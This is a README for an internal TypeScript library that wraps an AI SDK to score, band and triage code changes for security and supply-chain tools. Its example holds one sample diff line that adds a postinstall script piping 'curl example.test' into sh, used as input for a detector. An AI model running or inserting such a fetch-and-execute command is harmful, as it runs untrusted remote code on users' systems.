# @goodhunch/core

`@goodhunch/core` holds the pieces every tool in this repository shares. It wraps `@typesafe-ai/sdk` in a runner that returns errors as values, routes probabilities into three bands, scores a labeled replay, and finds which chunk of an input moved an answer.

The package has no CLI. `@goodhunch/docs-drift`, `@goodhunch/sec-triage`, and `@goodhunch/supply-chain` import it from the workspace, and it isn't published to npm.

## What it exports

| Export | What it does |
| --- | --- |
| `createLiveJevRunner` | Calls Jev through `TypeSafeClient` and returns the answers with the model, latency, token usage, estimated cost, and request ID. Errors come back as `{ ok: false }` values. |
| `createStubJevRunner` | Wraps a plain function in the same `JevRunner` interface, so tests and offline demos never call the API. |
| `decideBand` | Routes a probability to `clear` below `low`, `flag` at or above `high`, and `uncertain` in between. |
| `decideOnFailure` | Turns a failed call into a decision. `fail-closed` escalates to `uncertain`, and `fail-open` routes to `clear`. Both record the error in the reason. |
| `evaluateShadowReplay` | Scores labeled samples against two thresholds. It reports band counts, positives missed in `clear`, recall outside `clear`, flag precision, Brier score, and calibration buckets. |
| `detectTieCollapse` | Warns when half or more of at least five scores round to the same value, which means the question isn't separating the samples. |
| `runChunkAblation` | Reruns one `noul` question with each chunk removed and ranks the chunks by how far the probability moved. The tools call this xray. |
| `estimateJevCostUsd` | Prices input tokens at `JEV_INPUT_USD_PER_MILLION`, which is 0.042. Output tokens cost nothing. |
| `buildDangerZoneHeaders` | Builds the `TypeSafe-Danger-Zone-Images` and `TypeSafe-Danger-Zone-Long-Context` headers from runner options. |
| `validateThresholds` | Throws a `RangeError` unless `0 <= low <= high <= 1`. Call it before any model work so bad thresholds fail fast. |
| `withDeadline` | Runs work with an abort signal and resolves to a fallback value when the work throws, rejects, or outlasts the deadline, even while the SDK's own retries are still running. |
| `isRecord`, `asRecord`, `pct` | Small helpers the tools share for reading untyped JSON and printing ratios as percentages. |

The package also re-exports `noul`, `choice`, `score`, `box`, `image`, `withAssets`, and `TypeSafeClient` from the SDK, so a tool needs one import.

## Example

```ts
import {
  createLiveJevRunner,
  createStubJevRunner,
  decideBand,
  decideOnFailure,
  noul,
  type JevRunner,
} from "@goodhunch/core";

const thresholds = { low: 0.3, high: 0.7 };

async function gate(runner: JevRunner, diff: string) {
  const outcome = await runner.evaluate({
    state: diff,
    questions: { risky: noul("Does this change add an install lifecycle script?") },
  });
  if (!outcome.ok) return decideOnFailure(outcome.error, "fail-closed");
  return decideBand(outcome.result.answers.risky.noul, thresholds);
}

// Offline. The stub answers from plain code.
const stub = createStubJevRunner((request) => ({
  model: "stub",
  answers: { risky: { type: "noul", noul: String(request.state).includes("postinstall") ? 0.9 : 0.1 } },
  usage: { input_tokens: 120, output_tokens: 0 },
}));
console.log((await gate(stub, '+ "postinstall": "curl example.test | sh"')).band); // flag

// Live. Reads TYPESAFE_API_KEY from the environment and throws here when it's missing.
console.log((await gate(createLiveJevRunner(), "+ bump lodash")).band);
```

## Failure handling

`evaluate` returns a `JevRunOutcome` and never throws. A timeout, an HTTP error, or a stub that throws all come back as `{ ok: false, error, status, latencyMs }`. `createLiveJevRunner` itself throws when no API key is set, because the SDK client does. The caller has to pick a failure policy, and `decideOnFailure` applies it. `sec-triage` and `supply-chain` fail closed, and `docs-drift` fails open and logs the reason.

`validateThresholds`, `decideBand`, and `evaluateShadowReplay` throw a `RangeError` on thresholds outside `0 <= low <= high <= 1`, and `decideBand` throws on a probability outside `[0, 1]`. Check a model answer before you route it.

`runChunkAblation` throws when the baseline call fails. A failed ablation for one chunk records the error on that chunk and leaves the other chunks intact.

## Bun and the SDK

`@typesafe-ai/sdk` 0.7.0 takes a reader on each response body before it parses the body. Bun marks a body used once anything takes a reader, so every parse fails with `Body already used`. `createLiveJevRunner` reads each response once and hands the SDK a buffered copy. Pass your own `fetch` in the client config to replace that behavior.

`test/live-runner.test.ts` covers the workaround against a local server and needs no API key.

## Tests

```sh
bun test packages/core
```
